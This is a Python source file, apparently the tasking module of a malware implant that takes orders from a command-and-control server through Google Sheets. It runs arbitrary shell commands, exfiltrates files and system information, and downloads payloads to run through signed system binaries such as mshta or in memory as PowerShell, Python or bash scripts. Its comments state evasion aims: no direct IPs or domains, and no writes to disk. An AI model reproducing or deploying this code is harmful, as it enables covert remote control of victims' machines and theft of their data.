"""
Agent tasking module - receives and executes commands from C2
"""
import os
import subprocess
from pathlib import Path
import sys
_project_root = str(Path(__file__).parent.parent)
if _project_root not in sys.path:
    sys.path.insert(0, _project_root)

from common.config import AGENT_CREDENTIALS, DATA_TYPES
from common.utils import get_timestamp
from common.sheet_manager import AgentSheetManager
from agent.payload_loader import SheetBasedPayloadLoader


class AgentTasking:
    """Handles command execution and task management"""

    def __init__(self, agent_sheet_id: str, exfiltrator):
        self.agent_sheet_id = agent_sheet_id
        self.sheet_manager = AgentSheetManager(AGENT_CREDENTIALS, agent_sheet_id)
        self.exfiltrator = exfiltrator
        self.payload_loader = SheetBasedPayloadLoader(agent_sheet_id)

    def poll_tasks(self) -> list:
        """Poll for pending tasks from C2"""
        try:
            pending_tasks = self.sheet_manager.get_pending_tasks()
            return pending_tasks
        except Exception as e:
            print(f"[!] Error polling tasks: {e}")
            return []

    def execute_task(self, task: dict):
        """Execute a task and report result"""
        task_id = task.get('Task_ID')
        command = task.get('Command')
        args = task.get('Args', '')

        print(f"[*] Executing task: {task_id}")
        print(f"    Command: {command}")
        print(f"    Args: {args}")

        # Update status to running
        self.sheet_manager.update_task_status(
            task_id,
            'running',
            get_timestamp()
        )

        try:
            # Execute command
            result_session_id = None

            if command == 'download':
                # Exfiltrate file
                result_session_id = self.cmd_download(args)

            elif command == 'shell':
                # Execute shell command
                result_session_id = self.cmd_shell(args)

            elif command == 'sysinfo':
                # Gather system information
                result_session_id = self.cmd_sysinfo()

            elif command == 'ls' or command == 'dir':
                # List directory
                result_session_id = self.cmd_list_directory(args)

            elif command == 'pwd':
                # Print working directory
                result_session_id = self.cmd_pwd()

            elif command == 'execute_payload':
                # Download and execute payload from sheet
                result_session_id = self.cmd_execute_payload(args)

            elif command == 'execute_script':
                # Download and execute script from sheet (memory execution)
                result_session_id = self.cmd_execute_script(args)

            else:
                raise ValueError(f"Unknown command: {command}")

            # Update status to completed
            self.sheet_manager.update_task_status(
                task_id,
                'completed',
                get_timestamp(),
                result_session_id or 'success'
            )

            print(f"[+] Task completed: {task_id}")

        except Exception as e:
            print(f"[!] Task failed: {e}")
            self.sheet_manager.update_task_status(
                task_id,
                'failed',
                get_timestamp(),
                str(e)
            )

    def cmd_download(self, file_path: str) -> str:
        """Download (exfiltrate) a file"""
        if not os.path.exists(file_path):
            raise FileNotFoundError(f"File not found: {file_path}")

        session_id = self.exfiltrator.exfiltrate_file(file_path)
        return session_id

    def cmd_shell(self, command: str) -> str:
        """Execute shell command and exfiltrate output"""
        try:
            result = subprocess.run(
                command,
                shell=True,
                capture_output=True,
                text=True,
                timeout=60
            )

            output = f"=== Command: {command} ===\n"
            output += f"Exit Code: {result.returncode}\n\n"
            output += "=== STDOUT ===\n"
            output += result.stdout
            output += "\n=== STDERR ===\n"
            output += result.stderr

            session_id = self.exfiltrator.exfiltrate_text(
                output,
                data_type=DATA_TYPES['COMMAND_OUTPUT']
            )
            return session_id

        except subprocess.TimeoutExpired:
            raise Exception("Command timeout (60s)")

    def cmd_sysinfo(self) -> str:
        """Gather and exfiltrate system information"""
        import platform
        import socket

        info = []
        info.append("=== SYSTEM INFORMATION ===\n")
        info.append(f"Hostname: {socket.gethostname()}")
        info.append(f"System: {platform.system()}")
        info.append(f"Release: {platform.release()}")
        info.append(f"Version: {platform.version()}")
        info.append(f"Machine: {platform.machine()}")
        info.append(f"Processor: {platform.processor()}")
        info.append(f"Python: {platform.python_version()}")

        try:
            import psutil
            info.append(f"\nCPU Count: {psutil.cpu_count()}")
            info.append(f"CPU Usage: {psutil.cpu_percent()}%")
            mem = psutil.virtual_memory()
            info.append(f"Memory Total: {mem.total / (1024**3):.2f} GB")
            info.append(f"Memory Available: {mem.available / (1024**3):.2f} GB")
            info.append(f"Memory Used: {mem.percent}%")
        except ImportError:
            info.append("\npsutil not available - limited system info")

        output = "\n".join(info)
        session_id = self.exfiltrator.exfiltrate_text(
            output,
            data_type=DATA_TYPES['COMMAND_OUTPUT']
        )
        return session_id

    def cmd_list_directory(self, path: str = '.') -> str:
        """List directory contents"""
        if not path:
            path = '.'

        if not os.path.exists(path):
            raise FileNotFoundError(f"Path not found: {path}")

        output = [f"=== Directory Listing: {os.path.abspath(path)} ===\n"]

        try:
            entries = os.listdir(path)
            for entry in sorted(entries):
                full_path = os.path.join(path, entry)
                if os.path.isdir(full_path):
                    output.append(f"[DIR]  {entry}")
                else:
                    size = os.path.getsize(full_path)
                    output.append(f"[FILE] {entry} ({size} bytes)")
        except PermissionError:
            output.append(f"Permission denied: {path}")

        result = "\n".join(output)
        session_id = self.exfiltrator.exfiltrate_text(
            result,
            data_type=DATA_TYPES['COMMAND_OUTPUT']
        )
        return session_id

    def cmd_pwd(self) -> str:
        """Get current working directory"""
        cwd = os.getcwd()
        session_id = self.exfiltrator.exfiltrate_text(
            f"Current Directory: {cwd}",
            data_type=DATA_TYPES['COMMAND_OUTPUT']
        )
        return session_id

    def cmd_execute_payload(self, args: str) -> str:
        """
        Download payload from sheet and execute via LOLBin

        THIS MAINTAINS C2 ARCHITECTURE: All communication via Google Sheets API

        Args format: "session_id|lolbin_method"
        Example: "abc123|mshta"
        Example: "def456|auto" (auto-detect best method)

        Workflow:
        1. C2 uploads payload chunks to this agent's sheet
        2. Agent downloads chunks from sheet
        3. Agent reassembles payload
        4. Agent executes via LOLBin (Microsoft/Apple signed binary)
        """
        try:
            if '|' not in args:
                raise ValueError("Args format: session_id|lolbin_method")

            session_id, lolbin_method = args.split('|', 1)

            # Download and execute from sheet
            success = self.payload_loader.execute_payload_lolbin(session_id, lolbin_method)

            result = f"Sheet-based Payload Execution\n"
            result += f"Session ID: {session_id}\n"
            result += f"LOLBin Method: {lolbin_method}\n"
            result += f"Status: {'Success' if success else 'Failed'}\n"
            result += f"\n✓ All traffic via Google Sheets API (no direct IPs/domains)\n"

            result_session_id = self.exfiltrator.exfiltrate_text(
                result,
                data_type=DATA_TYPES['COMMAND_OUTPUT']
            )
            return result_session_id

        except Exception as e:
            raise Exception(f"Payload execution failed: {e}")

    def cmd_execute_script(self, args: str) -> str:
        """
        Download and execute script from sheet (memory execution)

        No files written to disk - executes in memory

        Args format: "session_id|script_type"
        Example: "abc123|python"
        Example: "def456|powershell"
        Example: "ghi789|bash"
        """
        try:
            if '|' not in args:
                raise ValueError("Args format: session_id|script_type")

            session_id, script_type = args.split('|', 1)

            # Download and execute script inline
            success = self.payload_loader.execute_script_from_sheet(session_id, script_type)

            result = f"Sheet-based Script Execution\n"
            result += f"Session ID: {session_id}\n"
            result += f"Script Type: {script_type}\n"
            result += f"Status: {'Success' if success else 'Failed'}\n"
            result += f"Execution: Memory-only (no disk writes)\n"
            result += f"\n✓ All traffic via Google Sheets API\n"

            result_session_id = self.exfiltrator.exfiltrate_text(
                result,
                data_type=DATA_TYPES['COMMAND_OUTPUT']
            )
            return result_session_id

        except Exception as e:
            raise Exception(f"Script execution failed: {e}")
